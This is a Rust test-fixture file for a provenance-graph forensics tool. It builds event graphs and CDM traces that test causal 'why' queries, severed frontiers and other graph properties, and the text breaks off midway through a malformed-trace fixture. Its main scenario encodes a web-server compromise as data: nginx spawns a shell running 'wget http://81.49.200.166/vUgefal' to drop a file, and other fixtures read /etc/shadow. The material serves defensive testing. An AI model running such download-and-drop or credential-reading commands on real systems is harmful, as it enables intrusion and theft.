//! Hand-built provenance scenarios.
//!
//! Each scenario pins exactly one claim from the design spec. They are built
//! through `GraphBuilder`'s public API rather than parsed from telemetry, so
//! they stay independent of any adapter.

use aetia_graph::{Graph, GraphBuilder, PushOutcome};
use aetia_model::{
    Attribution, EdgeKind, EntityId, EntityRef, Event, Fidelity, NodeAttrs, NodeKind, Severed,
    Timestamp,
};

pub mod auditd;
pub use auditd::{
    auditd_clean_enriched_trace, auditd_clean_trace, auditd_damaged_trace, auditd_deletion_trace,
    auditd_false_dependency_trace, auditd_inode_reuse_trace, auditd_on_machines,
    auditd_open_directories_trace, auditd_pid_reuse_trace, auditd_shared_socket_trace,
};
pub mod synthetic;
pub mod sysmon;
pub use synthetic::{synthetic_trace, SyntheticTargets};

pub const NET: u128 = 0x01;
pub const NGINX: u128 = 0x02;
pub const SH: u128 = 0x03;
pub const WGET: u128 = 0x04;
pub const DROPPED: u128 = 0x05;
pub const SHADOW: u128 = 0x06;
pub const SECOND_DROPPED: u128 = 0x07;
pub const READER: u128 = 0x08;
pub const NOISY: u128 = 0x09;
pub const OPERATOR: u128 = 0x0a;
pub const SECOND_NET: u128 = 0x0b;
pub const SECOND_PROC: u128 = 0x0c;
pub const SHARED_FILE: u128 = 0x0d;
pub const PIPE: u128 = 0x0e;
pub const WIDENING_TARGET: u128 = 0x0f;
pub const WIDENING_RELAXED: u128 = 0x10;
pub const WIDENING_W1: u128 = 0x11;
pub const WIDENING_W2: u128 = 0x12;
pub const WIDENING_W3: u128 = 0x13;
pub const WIDENING_SOURCE: u128 = 0x14;
pub const WIDENING_FWD_SOURCE: u128 = 0x15;
pub const WIDENING_FWD_RELAXED: u128 = 0x16;
pub const WIDENING_FWD_W1: u128 = 0x17;
pub const WIDENING_FWD_W2: u128 = 0x18;
pub const WIDENING_FWD_W3: u128 = 0x19;
pub const WIDENING_FWD_SINK: u128 = 0x1a;

fn process(id: u128, pid: u32, cmdline: &str, exe: &str) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::Process);
    r.attrs = NodeAttrs {
        pid: Some(pid),
        cmdline: Some(cmdline.to_string()),
        exe_path: Some(exe.to_string()),
        ..NodeAttrs::default()
    };
    r
}

fn file(id: u128, path: &str) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::File);
    r.attrs = NodeAttrs {
        path: Some(path.to_string()),
        ..NodeAttrs::default()
    };
    r
}

fn endpoint(id: u128, addr: &str, port: u16) -> EntityRef {
    let mut r = EntityRef::new(EntityId(id), NodeKind::NetworkEndpoint);
    r.attrs = NodeAttrs {
        remote_addr: Some(addr.to_string()),
        remote_port: Some(port),
        ..NodeAttrs::default()
    };
    r
}

fn push(b: &mut GraphBuilder, ts: i64, kind: EdgeKind, src: EntityRef, dst: EntityRef, off: u64) {
    let outcome = b.push(Event {
        ts: Timestamp(ts),
        kind,
        src,
        dst,
        source_offset: off,
    });
    assert!(
        matches!(outcome, PushOutcome::Accepted(_)),
        "fixture event was rejected: {outcome:?}"
    );
}

pub fn wget_drop_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "wget-drop");
    let net = || endpoint(NET, "81.49.200.166", 80);
    let nginx = || {
        process(
            NGINX,
            4721,
            "nginx: worker process",
            "/usr/local/sbin/nginx",
        )
    };
    let sh = || {
        process(
            SH,
            4988,
            "/bin/sh -c wget http://81.49.200.166/vUgefal",
            "/bin/sh",
        )
    };
    let wget = || {
        process(
            WGET,
            4991,
            "wget http://81.49.200.166/vUgefal",
            "/usr/bin/wget",
        )
    };
    let dropped = || file(DROPPED, "/tmp/vUgefal");

    push(&mut b, 1_000, EdgeKind::Recv, net(), nginx(), 18_402_119);
    push(&mut b, 2_000, EdgeKind::Spawn, nginx(), sh(), 18_419_006);
    push(&mut b, 3_000, EdgeKind::Spawn, sh(), wget(), 18_419_112);
    push(
        &mut b,
        4_000,
        EdgeKind::Write,
        wget(),
        dropped(),
        18_429_372,
    );
    b
}

/// The motivating scenario from the spec: an inbound connection reaches nginx,
/// which spawns a shell, which spawns wget, which writes the dropped file.
pub fn wget_drop() -> Graph {
    wget_drop_builder().freeze(Fidelity::unqualified())
}

pub fn false_dependency_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "false-dependency");
    let wget = || process(WGET, 4991, "wget http://host/vUgefal", "/usr/bin/wget");
    let dropped = || file(DROPPED, "/tmp/vUgefal");
    let shadow = || file(SHADOW, "/etc/shadow");

    push(&mut b, 4_000, EdgeKind::Write, wget(), dropped(), 1);
    push(&mut b, 5_000, EdgeKind::Read, shadow(), wget(), 2);
    b
}

/// The decisive fixture. wget writes the file at t=4000 and only afterwards
/// reads /etc/shadow at t=5000. A time-respecting `why(/tmp/vUgefal)` must not
/// contain the secret; a time-blind one will.
pub fn false_dependency() -> Graph {
    false_dependency_builder().freeze(Fidelity::unqualified())
}

pub fn recreated_path_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "recreated-path");
    let wget = || process(WGET, 4991, "wget http://host/vUgefal", "/usr/bin/wget");
    let first = || file(DROPPED, "/tmp/vUgefal");
    let second = || file(SECOND_DROPPED, "/tmp/vUgefal");

    push(&mut b, 1_000, EdgeKind::Write, wget(), first(), 1);
    push(&mut b, 2_000, EdgeKind::Delete, wget(), first(), 2);
    push(&mut b, 3_000, EdgeKind::Create, wget(), second(), 3);
    push(&mut b, 4_000, EdgeKind::Write, wget(), second(), 4);
    b
}

/// One filesystem path, two object identities, as happens when a path is
/// deleted and re-created. Both must be explained, never collapsed.
pub fn recreated_path() -> Graph {
    recreated_path_builder().freeze(Fidelity::unqualified())
}

pub fn read_storm_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "read-storm");
    for i in 0..40_000u64 {
        push(
            &mut b,
            1_000 + i as i64,
            EdgeKind::Read,
            file(NOISY, "/var/log/messages"),
            process(READER, 700, "tail -f /var/log/messages", "/usr/bin/tail"),
            i,
        );
    }
    b
}

/// Forty thousand reads of one file by one process. The graph keeps every
/// edge; only the display layer may collapse them.
pub fn read_storm() -> Graph {
    read_storm_builder().freeze(Fidelity::unqualified())
}

pub fn cycle_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "cycle");
    let p = || process(READER, 900, "cache-daemon", "/usr/bin/cache-daemon");
    let f = || file(SHARED_FILE, "/var/cache/state");

    push(&mut b, 1_000, EdgeKind::Write, p(), f(), 1);
    push(&mut b, 2_000, EdgeKind::Read, f(), p(), 2);
    push(&mut b, 3_000, EdgeKind::Write, p(), f(), 3);
    push(&mut b, 4_000, EdgeKind::Read, f(), p(), 4);
    b
}

/// Mutual influence: the process writes the file, later reads it back, writes
/// again. A traversal must terminate and must not repeat a node.
pub fn cycle() -> Graph {
    cycle_builder().freeze(Fidelity::unqualified())
}

pub fn multi_root_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "multi-root");
    let net_a = || endpoint(NET, "81.49.200.166", 80);
    let net_b = || endpoint(SECOND_NET, "10.0.0.9", 443);
    let proc_a = || process(WGET, 4991, "wget http://81.49.200.166/x", "/usr/bin/wget");
    let proc_b = || {
        process(
            SECOND_PROC,
            5100,
            "curl https://10.0.0.9/y",
            "/usr/bin/curl",
        )
    };
    let shared = || file(SHARED_FILE, "/tmp/staged");

    push(&mut b, 1_000, EdgeKind::Recv, net_a(), proc_a(), 1);
    push(&mut b, 2_000, EdgeKind::Recv, net_b(), proc_b(), 2);
    push(&mut b, 3_000, EdgeKind::Write, proc_a(), shared(), 3);
    push(&mut b, 4_000, EdgeKind::Write, proc_b(), shared(), 4);
    b
}

/// Two independent entry points converge on one artifact. Both must be
/// classified as roots and neither dropped.
pub fn multi_root() -> Graph {
    multi_root_builder().freeze(Fidelity::unqualified())
}

pub fn widening_bound_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "widening-bound");
    let target = || file(WIDENING_TARGET, "/tmp/widening");
    let relaxed = || process(WIDENING_RELAXED, 6100, "stager", "/usr/bin/stager");
    let w1 = || process(WIDENING_W1, 6101, "worker-1", "/usr/bin/worker");
    let w2 = || process(WIDENING_W2, 6102, "worker-2", "/usr/bin/worker");
    let w3 = || process(WIDENING_W3, 6103, "worker-3", "/usr/bin/worker");
    let source = || endpoint(WIDENING_SOURCE, "10.0.0.7", 8080);

    // Pushed in timestamp order, which also fixes the node ids the heap's
    // tie-break reads. No assertion depends on which side of the tie wins,
    // only on the tie being broken by a total order; `closure.rs`'s own unit
    // test pins the order itself.
    push(&mut b, 10, EdgeKind::Write, relaxed(), target(), 1);
    push(&mut b, 15, EdgeKind::Spawn, relaxed(), w1(), 2);
    push(&mut b, 20, EdgeKind::Write, w1(), target(), 3);
    push(&mut b, 25, EdgeKind::Spawn, relaxed(), w2(), 4);
    push(&mut b, 30, EdgeKind::Write, w2(), target(), 5);
    push(&mut b, 30, EdgeKind::Recv, source(), relaxed(), 6);
    push(&mut b, 35, EdgeKind::Spawn, relaxed(), w3(), 7);
    push(&mut b, 40, EdgeKind::Write, w3(), target(), 8);
    b
}

/// A bound that widens, which is what separates the two frontier orders.
///
/// `relaxed` wrote the target at ts 10, so the direct one-hop path back from
/// the target admits nothing later than 10 and the `Recv` at 30 lies in that
/// bound's future. Reaching `relaxed` the long way, through the worker it
/// spawned at 35 that wrote the target at 40, widens its bound to 35 and the
/// `Recv` becomes admissible. So `source` is three hops back and reachable
/// only through the widened bound, and `relaxed` is reachable both at one
/// hop with a narrow bound and at two with a wide one.
///
/// Under a depth budget the level order expands `relaxed` twice: at one hop
/// with bound 10, and at two hops with bound 35, the widest of the three
/// second-level bounds 15, 25 and 35. Bound order expands it once, at 35.
/// The answer is the same either way.
pub fn widening_bound() -> Graph {
    widening_bound_builder().freeze(Fidelity::unqualified())
}

pub fn widening_bound_forward_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "widening-bound-forward");
    let source = || endpoint(WIDENING_FWD_SOURCE, "10.0.0.8", 9090);
    let relaxed = || process(WIDENING_FWD_RELAXED, 6200, "stager", "/usr/bin/stager");
    let w1 = || process(WIDENING_FWD_W1, 6201, "worker-1", "/usr/bin/worker");
    let w2 = || process(WIDENING_FWD_W2, 6202, "worker-2", "/usr/bin/worker");
    let w3 = || process(WIDENING_FWD_W3, 6203, "worker-3", "/usr/bin/worker");
    let sink = || file(WIDENING_FWD_SINK, "/tmp/widening-fwd");

    // Timestamp order again, which fixes the node ids: source 0, w3 1,
    // relaxed 2, w2 3, sink 4, w1 5. The two events at ts 20 create the tie.
    push(&mut b, 10, EdgeKind::Recv, source(), w3(), 1);
    push(&mut b, 15, EdgeKind::Spawn, w3(), relaxed(), 2);
    push(&mut b, 20, EdgeKind::Recv, source(), w2(), 3);
    push(&mut b, 20, EdgeKind::Write, relaxed(), sink(), 4);
    push(&mut b, 25, EdgeKind::Spawn, w2(), relaxed(), 5);
    push(&mut b, 30, EdgeKind::Recv, source(), w1(), 6);
    push(&mut b, 35, EdgeKind::Spawn, w1(), relaxed(), 7);
    push(&mut b, 40, EdgeKind::Recv, source(), relaxed(), 8);
    b
}

/// The forward mirror of `widening_bound`, where the widest window is the
/// EARLIEST rather than the latest.
///
/// A forward walk's bound widens only by moving earlier, and `outgoing` admits
/// `ts >= bound`, so `relaxed` reached directly from the source at ts 40
/// cannot yet see its own write at ts 20. Reached instead through the worker
/// the source contacted at ts 10, which spawned it at 15, its bound widens to
/// 15 and the write becomes admissible, bringing in `sink`.
///
/// This fixture is what witnesses the forward frontier order. Both orders
/// return the same six nodes and eight edges, so only the expansion count
/// tells them apart, and without it a forward key ordered the wrong way round
/// would pass every other test in the suite.
pub fn widening_bound_forward() -> Graph {
    widening_bound_forward_builder().freeze(Fidelity::unqualified())
}

pub fn severed_frontier_builder() -> GraphBuilder {
    let mut b = GraphBuilder::new("fixture", "severed-frontier");
    let pipe = || EntityRef::new(EntityId(PIPE), NodeKind::Pipe);
    let writer = || process(WGET, 4991, "payload-writer", "/usr/bin/payload-writer");
    let payload = || file(DROPPED, "/tmp/payload");

    push(&mut b, 2_000, EdgeKind::PipeRead, pipe(), writer(), 1);
    push(&mut b, 3_000, EdgeKind::Write, writer(), payload(), 2);
    b.note_drop(
        &[Attribution {
            entity: EntityId(PIPE),
            severed: Severed::Inbound,
        }],
        "EVENT_WRITE whose subject was never defined",
    );
    b
}

/// The counterpart to `false_dependency` for the second correctness claim: an
/// explanation that stops because data is missing must say so. The pipe's only
/// inbound edge was lost to a dropped write whose subject no record defined,
/// so `why(/tmp/payload)` ends on the pipe and must report it as a severed
/// frontier, never as a root, with `complete: false`.
///
/// The same scenario as `severed_frontier_trace`, built through the builder
/// rather than read from CDM, so the rendered output can be pinned by golden
/// without an adapter in the loop.
pub fn severed_frontier() -> Graph {
    severed_frontier_builder().freeze(Fidelity::unqualified())
}

/// A route exists, and a node the search expands BEFORE reaching the target
/// had its outbound edges dropped. The route is real; its minimality is not,
/// because the dropped edges could have been a shorter way round.
pub fn path_severed_shallow() -> Graph {
    let mut b = GraphBuilder::new("fixture", "path-severed-shallow");
    let start = || process(SH, 100, "start", "/usr/bin/start");
    let mid = || file(SHARED_FILE, "/tmp/mid");
    let end = || process(WGET, 101, "end", "/usr/bin/end");

    push(&mut b, 1_000, EdgeKind::Write, start(), mid(), 1);
    push(&mut b, 2_000, EdgeKind::Read, mid(), end(), 2);
    b.note_drop(
        &[Attribution {
            entity: EntityId(SH),
            severed: Severed::Outbound,
        }],
        "an outbound edge of the start process was dropped",
    );
    b.freeze(Fidelity::unqualified())
}

/// No route exists, and the node the search exhausts had its outbound edges
/// dropped. The absence is therefore unproven: the dropped edges could have
/// been the route.
pub fn path_severed_frontier() -> Graph {
    let mut b = GraphBuilder::new("fixture", "path-severed-frontier");
    let start = || process(SH, 100, "start", "/usr/bin/start");
    let mid = || file(SHARED_FILE, "/tmp/mid");
    let island = || file(DROPPED, "/tmp/island");
    let island_reader = || process(READER, 102, "reader", "/usr/bin/reader");

    push(&mut b, 1_000, EdgeKind::Write, start(), mid(), 1);
    // `island` is reachable from nothing: the search from `start` exhausts at
    // `mid`, whose onward edges were dropped.
    push(&mut b, 5_000, EdgeKind::Read, island(), island_reader(), 2);
    b.note_drop(
        &[Attribution {
            entity: EntityId(SHARED_FILE),
            severed: Severed::Outbound,
        }],
        "the onward edges of /tmp/mid were dropped",
    );
    b.freeze(Fidelity::unqualified())
}

/// A route exists at level 1, and the only severance is DEEPER than the level
/// that found it, so it cannot hide anything shorter. This pins the bound in
/// the spec's section 2: the rule must not flag severance it never expanded.
pub fn path_severed_deeper() -> Graph {
    let mut b = GraphBuilder::new("fixture", "path-severed-deeper");
    let start = || process(SH, 100, "start", "/usr/bin/start");
    let target = || file(SHARED_FILE, "/tmp/target");
    let beyond = || process(WGET, 101, "beyond", "/usr/bin/beyond");

    push(&mut b, 1_000, EdgeKind::Write, start(), target(), 1);
    push(&mut b, 2_000, EdgeKind::Read, target(), beyond(), 2);
    b.note_drop(
        &[Attribution {
            entity: EntityId(WGET),
            severed: Severed::Outbound,
        }],
        "an outbound edge beyond the target was dropped",
    );
    b.freeze(Fidelity::unqualified())
}

/// Two expanded nodes are severed outbound, and they enter the search's
/// severed list in DESCENDING id order (`start` is expanded first and has the
/// higher id). Its only job is the ordering contract: `severed_at` must come
/// back sorted ascending whatever order the search found them in.
pub fn path_severed_ordered() -> Graph {
    let mut b = GraphBuilder::new("fixture", "path-severed-ordered");
    let start = || process(SH, 100, "start", "/usr/bin/start");
    let mid = || process(READER, 102, "mid", "/usr/bin/mid");
    let tail = || file(SHARED_FILE, "/tmp/tail");
    let end = || process(WGET, 101, "end", "/usr/bin/end");

    // Declared first so that `mid` takes the lower node id.
    push(&mut b, 500, EdgeKind::Write, mid(), tail(), 1);
    push(&mut b, 1_000, EdgeKind::Spawn, start(), mid(), 2);
    push(&mut b, 3_000, EdgeKind::Spawn, mid(), end(), 3);
    b.note_drop(
        &[
            Attribution {
                entity: EntityId(SH),
                severed: Severed::Outbound,
            },
            Attribution {
                entity: EntityId(READER),
                severed: Severed::Outbound,
            },
        ],
        "the outbound edges of both start and mid were dropped",
    );
    b.freeze(Fidelity::unqualified())
}

/// Two expanded nodes are severed outbound by two SEPARATE `note_drop` calls,
/// so each carries its OWN reason, and `mid` is severed in both directions
/// while `start` is severed outbound only.
///
/// It exists because no other fixture can tell a per-node reason from the
/// first severed node's reason broadcast to all of them: four sever exactly
/// one node, and `path_severed_ordered` severs two through a single
/// `note_drop`, so both read the same string. Appendix A tells an operator to
/// read that reason to tell an expected gap from real damage, so a renderer
/// that attached the wrong node's reason would send the investigation at the
/// wrong telemetry record and nothing would notice.
///
/// `mid`'s inbound severance is what makes the two `direction` values differ:
/// `severed[].direction` reports what the node LOST, so `mid` must read
/// `both` where `start` reads `outbound`. Inbound severance does not affect
/// which nodes a forward search reports, so the route and `severed_at` are the
/// same as they would be without it.
pub fn path_severed_two_reasons() -> Graph {
    let mut b = GraphBuilder::new("fixture", "path-severed-two-reasons");
    let start = || process(SH, 100, "start", "/usr/bin/start");
    let mid = || process(READER, 102, "mid", "/usr/bin/mid");
    let end = || process(WGET, 101, "end", "/usr/bin/end");

    push(&mut b, 1_000, EdgeKind::Spawn, start(), mid(), 1);
    push(&mut b, 2_000, EdgeKind::Spawn, mid(), end(), 2);
    b.note_drop(
        &[Attribution {
            entity: EntityId(SH),
            severed: Severed::Outbound,
        }],
        "an exec by the start process was never recorded",
    );
    b.note_drop(
        &[Attribution {
            entity: EntityId(READER),
            severed: Severed::Both,
        }],
        "a write by the mid process named a file no record defines",
    );
    b.freeze(Fidelity::unqualified())
}

/// A route exists, and a node the search expanded on the way has had its
/// outbound edges dropped, but the ROUTE never visits it. The answer is
/// incomplete (the dropped edges could have been a shorter way), yet the severed
/// node is a side branch: a renderer that draws the route must not draw it.
pub fn path_severed_off_route() -> Graph {
    let mut b = GraphBuilder::new("fixture", "path-severed-off-route");
    let start = || process(SH, 100, "start", "/usr/bin/start");
    let step = || file(SHARED_FILE, "/tmp/step");
    let side = || file(DROPPED, "/tmp/side");
    let end = || process(WGET, 101, "end", "/usr/bin/end");

    push(&mut b, 1_000, EdgeKind::Write, start(), step(), 1);
    push(&mut b, 1_500, EdgeKind::Write, start(), side(), 2);
    push(&mut b, 2_000, EdgeKind::Read, step(), end(), 3);
    b.note_drop(
        &[Attribution {
            entity: EntityId(DROPPED),
            severed: Severed::Outbound,
        }],
        "the onward edges of /tmp/side were dropped",
    );
    b.freeze(Fidelity::unqualified())
}

/// Every scenario as an unfrozen builder, so a caller can change how it is
/// frozen. `all()` is this list frozen plainly; the deduplication tests freeze
/// it a second way and compare.
/// An endpoint carrying BOTH a local and a remote address, each with its own
/// port. Every other fixture's endpoint sets only the remote pair, so this is
/// the only graph in which an address selector can be caught pairing one
/// address with the other's port.
///
/// Deliberately not in `builders()`: the sweep tests assert over the seven
/// scenario fixtures, and section 8 names that count.
pub fn dual_addressed_endpoint() -> Graph {
    let mut b = GraphBuilder::new("fixture", "dual-addressed-endpoint");
    let dual = || {
        let mut r = EntityRef::new(EntityId(NET), NodeKind::NetworkEndpoint);
        r.attrs = NodeAttrs {
            local_addr: Some("10.0.0.1".to_string()),
            local_port: Some(1234),
            remote_addr: Some("9.9.9.9".to_string()),
            remote_port: Some(80),
            ..NodeAttrs::default()
        };
        r
    };
    // A second endpoint sharing the first's LOCAL address on a different port,
    // so a lookup by address alone has two hits to return and cannot pass by
    // returning the first node it sees.
    let sibling = || {
        let mut r = EntityRef::new(EntityId(SECOND_NET), NodeKind::NetworkEndpoint);
        r.attrs = NodeAttrs {
            local_addr: Some("10.0.0.1".to_string()),
            local_port: Some(5678),
            ..NodeAttrs::default()
        };
        r
    };
    let proc = || process(NGINX, 4721, "nginx", "/usr/local/sbin/nginx");

    push(&mut b, 1_000, EdgeKind::Recv, dual(), proc(), 1);
    push(&mut b, 2_000, EdgeKind::Recv, sibling(), proc(), 2);
    b.freeze(Fidelity::unqualified())
}

/// One path and one pid on each of two hosts, and a file only the first has.
pub fn two_hosts_builder() -> GraphBuilder {
    fn on(host: &str, mut r: EntityRef) -> EntityRef {
        r.attrs.host = Some(host.into());
        r
    }
    let cat = |id, host| on(host, process(id, 100, "cat /etc/passwd", "/bin/cat"));
    let passwd = |id, host| on(host, file(id, "/etc/passwd"));
    let copy = on("alpha", file(0x23, "/tmp/alpha-only"));
    let mut b = GraphBuilder::new("fixture", "two-hosts");
    let (a, c) = (passwd(0x21, "alpha"), cat(0x22, "alpha"));
    push(&mut b, 1_000, EdgeKind::Read, a, c.clone(), 1);
    push(&mut b, 2_000, EdgeKind::Write, c, copy, 2);
    let (a, c) = (passwd(0x24, "beta"), cat(0x25, "beta"));
    push(&mut b, 3_000, EdgeKind::Read, a, c, 3);
    b
}

pub fn two_hosts() -> Graph {
    two_hosts_builder().freeze(Fidelity::unqualified())
}

/// Two files that had other names before. The second takes the first one's.
pub fn renamed_builder() -> GraphBuilder {
    let mv = || process(WGET, 4991, "mv", "/bin/mv");
    let renamed = |id, from: &str, to| {
        let mut f = file(id, to);
        f.attrs.former_path = Some(from.into());
        f
    };
    let mut b = GraphBuilder::new("fixture", "renamed");
    let log = file(0x41, "/var/log/app.log");
    push(&mut b, 1_000, EdgeKind::Write, mv(), log, 1);
    for (i, (id, from, to)) in [
        (0x41, "/var/log/app.log", "/var/log/app.log.1"),
        (0x42, "/tmp/app.new", "/var/log/app.log"),
        (0x41, "/var/log/app.log.1", "/var/log/app.log.2"),
    ]
    .into_iter()
    .enumerate()
    {
        let n = 2 + i as u64;
        let f = renamed(id, from, to);
        push(&mut b, 1_000 * n as i64, EdgeKind::Rename, mv(), f, n);
    }
    b
}

/// Files of Windows and of Linux, each read once by one process. `cmd.exe` is
/// on two hosts, which spell it differently.
pub fn windows_and_linux_files() -> Graph {
    let mut b = GraphBuilder::new("fixture", "windows-and-linux-files");
    for (i, (host, path)) in [
        ("alpha", r"C:\Windows\System32\cmd.exe"),
        ("beta", r"c:\WINDOWS\system32\cmd.exe"),
        ("alpha", r"\\srv\Share\Plan.txt"),
        ("alpha", r"C:\Temp\É.txt"),
        ("alpha", "System"),
        ("gamma", "/tmp/A"),
        ("gamma", "/tmp/a"),
    ]
    .into_iter()
    .enumerate()
    {
        let n = i as u64;
        let mut f = file(0x31 + u128::from(n), path);
        f.attrs.host = Some(host.into());
        let reader = process(0x30, 7, "reader", "/bin/reader");
        push(&mut b, 1_000 + n as i64, EdgeKind::Read, f, reader, n);
    }
    b.freeze(Fidelity::unqualified())
}

pub fn builders() -> Vec<(&'static str, GraphBuilder)> {
    vec![
        ("wget-drop", wget_drop_builder()),
        ("false-dependency", false_dependency_builder()),
        ("recreated-path", recreated_path_builder()),
        ("read-storm", read_storm_builder()),
        ("cycle", cycle_builder()),
        ("multi-root", multi_root_builder()),
        ("severed-frontier", severed_frontier_builder()),
        ("two-hosts", two_hosts_builder()),
        ("renamed", renamed_builder()),
    ]
}

pub fn all() -> Vec<(&'static str, Graph)> {
    builders()
        .into_iter()
        .map(|(name, b)| (name, b.freeze(Fidelity::unqualified())))
        .collect()
}

/// Write every scenario into `dir` as `<name>.aetia`.
pub fn write_all(dir: &std::path::Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dir)?;
    for (name, graph) in all() {
        graph
            .write_snapshot(&dir.join(format!("{name}.aetia")))
            .map_err(|e| std::io::Error::other(e.to_string()))?;
    }
    Ok(())
}

use apache_avro::types::Value;

/// The permissive map-of-map schema every CDM fixture file is written with.
pub fn cdm_schema() -> apache_avro::Schema {
    apache_avro::Schema::parse_str(
        r#"{"type":"map","values":{"type":"map","values":["null","string","long",
           {"type":"fixed","name":"UUID","size":16}]}}"#,
    )
    .expect("fixture schema")
}

/// Inner-map values are a union in the schema, and apache-avro validates on
/// write, so each must be wrapped with its branch index. The outer map is not.
pub fn wrap(v: Value) -> Value {
    match v {
        Value::Null => Value::Union(0, Box::new(Value::Null)),
        Value::String(_) => Value::Union(1, Box::new(v)),
        Value::Long(_) => Value::Union(2, Box::new(v)),
        Value::Fixed(..) => Value::Union(3, Box::new(v)),
        other => other,
    }
}

/// The datum union as a single-entry map keyed by the fully qualified branch
/// name. A map rather than a record because the fixture schema is a
/// map-of-map.
pub fn datum(type_name: &str, fields: Vec<(&str, Value)>) -> Value {
    let inner: std::collections::HashMap<String, Value> = fields
        .into_iter()
        .map(|(k, v)| (k.to_string(), wrap(v)))
        .collect();
    Value::Map(std::collections::HashMap::from([(
        format!("{}.{}", aetia_cadets::CDM18_NAMESPACE, type_name),
        Value::Map(inner),
    )]))
}

/// A 16-byte CDM UUID whose last byte is `n`.
pub fn cdm_uuid(n: u8) -> Value {
    uuid128(n as u128)
}

/// A 16-byte CDM UUID carrying `n` big-endian, which is how the adapter reads
/// it back. `cdm_uuid` is this for the small ids the hand-built fixtures use.
pub(crate) fn uuid128(n: u128) -> Value {
    Value::Fixed(16, n.to_be_bytes().to_vec())
}

fn process_record(n: u8, pid: i64, start: i64) -> Value {
    datum(
        "Subject",
        vec![
            ("uuid", cdm_uuid(n)),
            ("type", Value::String("SUBJECT_PROCESS".into())),
            ("cid", Value::Long(pid)),
            ("startTimestampNanos", Value::Long(start)),
        ],
    )
}

fn event_record(n: u8, ty: &str, subject: u8, object: u8, ts: i64, path: Option<&str>) -> Value {
    let mut f = vec![
        ("uuid", cdm_uuid(n)),
        ("type", Value::String(ty.into())),
        ("subject", cdm_uuid(subject)),
        ("predicateObject", cdm_uuid(object)),
        ("timestampNanos", Value::Long(ts)),
    ];
    if let Some(p) = path {
        f.push(("predicateObjectPath", Value::String(p.into())));
    }
    datum("Event", f)
}

fn write_trace(
    dir: &std::path::Path,
    name: &str,
    records: &[Value],
) -> std::io::Result<std::path::PathBuf> {
    std::fs::create_dir_all(dir)?;
    let path = dir.join(name);
    aetia_cadets::write_ocf(&path, records, &cdm_schema())
        .map_err(|e| std::io::Error::other(e.to_string()))?;
    Ok(path)
}

/// The spec's worked example as CDM18 records, the same five-node chain as
/// `wget_drop`: an inbound connection reaches nginx, which forks a shell,
/// which forks wget, which writes the dropped file. Five entity records
/// (ordinals 0-4) then four events (ordinals 5-8).
pub fn wget_drop_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    write_trace(dir, "wget-drop-cdm.bin", &wget_records())
}

/// A wget-drop trace cut across two container files, with the Write event in
/// the second file and the File entity it names defined in the first. Reading
/// the two as one logical trace is the only way that edge exists.
pub fn split_trace(dir: &std::path::Path) -> std::io::Result<Vec<std::path::PathBuf>> {
    let all = wget_records();
    // The last record is the EVENT_WRITE; everything it names is before it.
    let cut = all.len() - 1;
    Ok(vec![
        write_trace(dir, "split-a.bin", &all[..cut])?,
        write_trace(dir, "split-b.bin", &all[cut..])?,
    ])
}

fn wget_records() -> Vec<Value> {
    vec![
        datum(
            "NetFlowObject",
            vec![
                ("uuid", cdm_uuid(1)),
                ("localAddress", Value::String("10.0.0.5".into())),
                ("localPort", Value::Long(44321)),
                ("remoteAddress", Value::String("81.49.200.166".into())),
                ("remotePort", Value::Long(80)),
            ],
        ),
        process_record(2, 4721, 100),
        process_record(3, 4988, 150),
        process_record(4, 4991, 200),
        datum("FileObject", vec![("uuid", cdm_uuid(5))]),
        event_record(90, "EVENT_RECVFROM", 2, 1, 1000, None),
        event_record(91, "EVENT_FORK", 2, 3, 2000, None),
        event_record(92, "EVENT_FORK", 3, 4, 3000, None),
        event_record(93, "EVENT_WRITE", 4, 5, 4000, Some("/tmp/vUgefal")),
    ]
}

/// A client that asks a server over a unix socket and writes the reply to a
/// file. CADETS gives each side of the connection its own object and nothing to
/// join them, so where the reply came from is not in the trace.
pub fn unix_socket_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    let socket = |n| {
        let ty = Value::String("FILE_OBJECT_UNIX_SOCKET".into());
        datum("FileObject", vec![("uuid", cdm_uuid(n)), ("type", ty)])
    };
    let records = vec![
        process_record(1, 100, 10),
        process_record(2, 200, 20),
        socket(3),
        socket(4),
        datum("FileObject", vec![("uuid", cdm_uuid(5))]),
        event_record(90, "EVENT_CREATE_OBJECT", 1, 3, 1000, None),
        event_record(91, "EVENT_WRITE", 1, 3, 2000, None),
        event_record(92, "EVENT_READ", 2, 4, 2100, None),
        event_record(93, "EVENT_WRITE", 2, 4, 2200, None),
        event_record(94, "EVENT_READ", 1, 3, 3000, None),
        event_record(95, "EVENT_WRITE", 1, 5, 4000, Some("/tmp/reply")),
    ];
    write_trace(dir, "unix-socket-cdm.bin", &records)
}

/// A known mix of what a build cannot use, plus one mappable event, so drop
/// accounting is exercised in both categories and in the fatal set.
/// Ten records:
/// - 2 entities (a process, a file) and 1 mapped event (EVENT_WRITE);
/// - GAP, no mapping here: a `MemoryObject`, a `SUBJECT_THREAD` subject, and
///   an `EVENT_OPEN`;
/// - DAMAGE: a `FileObject` with no uuid, a `Subject` with no type, an
///   `EVENT_READ` naming an object that was never defined, and an empty map
///   that is not a datum at all (counted malformed, which `--strict` fails on).
pub fn malformed_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    let records = vec![
        process_record(1, 4991, 100),
        datum("FileObject", vec![("uuid", cdm_uuid(2))]),
        datum("MemoryObject", vec![("uuid", cdm_uuid(3))]),
        datum(
            "Subject",
            vec![
                ("uuid", cdm_uuid(4)),
                ("type", Value::String("SUBJECT_THREAD".into())),
            ],
        ),
        datum("FileObject", vec![]),
        datum("Subject", vec![("uuid", cdm_uuid(5))]),
        Value::Map(Default::default()),
        event_record(90, "EVENT_WRITE", 1, 2, 1000, Some("/tmp/vUgefal")),
        event_record(91, "EVENT_OPEN", 1, 2, 1100, None),
